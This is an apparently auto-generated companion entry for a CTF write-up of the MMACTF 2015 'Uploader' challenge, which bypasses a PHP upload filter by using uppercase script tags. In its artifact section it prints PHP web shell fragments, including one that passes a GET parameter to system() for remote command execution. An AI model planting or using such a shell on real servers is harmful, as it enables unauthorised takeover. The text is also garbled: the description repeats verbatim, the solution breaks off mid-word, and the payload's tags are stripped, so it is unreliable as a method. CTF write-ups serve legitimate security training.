# Uploader (Web, 100pts)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-C98B62B72EB75887`
> Repository: bl4de/ctf
> Original path: 2015/MMACTF_2015/Uploader_Web100.md
> Source: https://github.com/bl4de/ctf/blob/7e48b1a697a898ac7a1e6856a91041afa529a8be/2015/MMACTF_2015/Uploader_Web100.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `file_upload`
**Platform:** 2015
**Difficulty:** 

## Description

This uploader deletes all /<\?|php/. So you cannot run php. http://recocta.chal.mmactf.link:9080/ http://recocta.chal.mmactf.link:9081/ (Mirror 1) http://recocta.chal.mmactf.link:9082/ (Mirror 2) http://recocta.chal.mmactf.link:9083/ (Mirror 3) You can only upload files whose name is matched by /^[a-zA-Z0-9]+\.[a-zA-Z0-9]+$/.

## Concept

This uploader deletes all /<\?|php/. So you cannot run php. http://recocta.chal.mmactf.link:9080/ http://recocta.chal.mmactf.link:9081/ (Mirror 1) http://recocta.chal.mmactf.link:9082/ (Mirror 2) http://recocta.chal.mmactf.link:9083/ (Mirror 3) You can only upload files whose name is matched by /^[a-zA-Z0-9]+\.[a-zA-Z0-9]+$/.

## Objective

Reproduce the documented solution for Uploader (Web, 100pts) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Solution

## Tools

file

## Phases

### exploitation: Solution

Web page contains only one simple upload form: Each file is accesible after uploading, so we can try to upload some simple shell to find the flag, which should be placed somewhere on the server. As we can't use regular PHP script tags, so we have to find another way to upload PHP shell and execute it. We can use _script_ tag with language set to PHP (we are using uppercases here as lower cases are deleted): This won't work in the future versions of PHP, as from PHP 7 ASP tags and _script_ tags w

Documented artifact:

	 
		if (isset($_GET['c'])) {echo $_GET['c'];}
	
goResult of 
	 
		if(isset($_GET['c'])){echo $_GET['c'];}
	

 
	$output="";if (isset($_GET['c'])){$output=@system($_GET['c']);};

## Source

- Repository: `bl4de/ctf`
- Path: `2015/MMACTF_2015/Uploader_Web100.md`
- Commit: `7e48b1a697a898ac7a1e6856a91041afa529a8be`
- URL: https://github.com/bl4de/ctf/blob/7e48b1a697a898ac7a1e6856a91041afa529a8be/2015/MMACTF_2015/Uploader_Web100.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
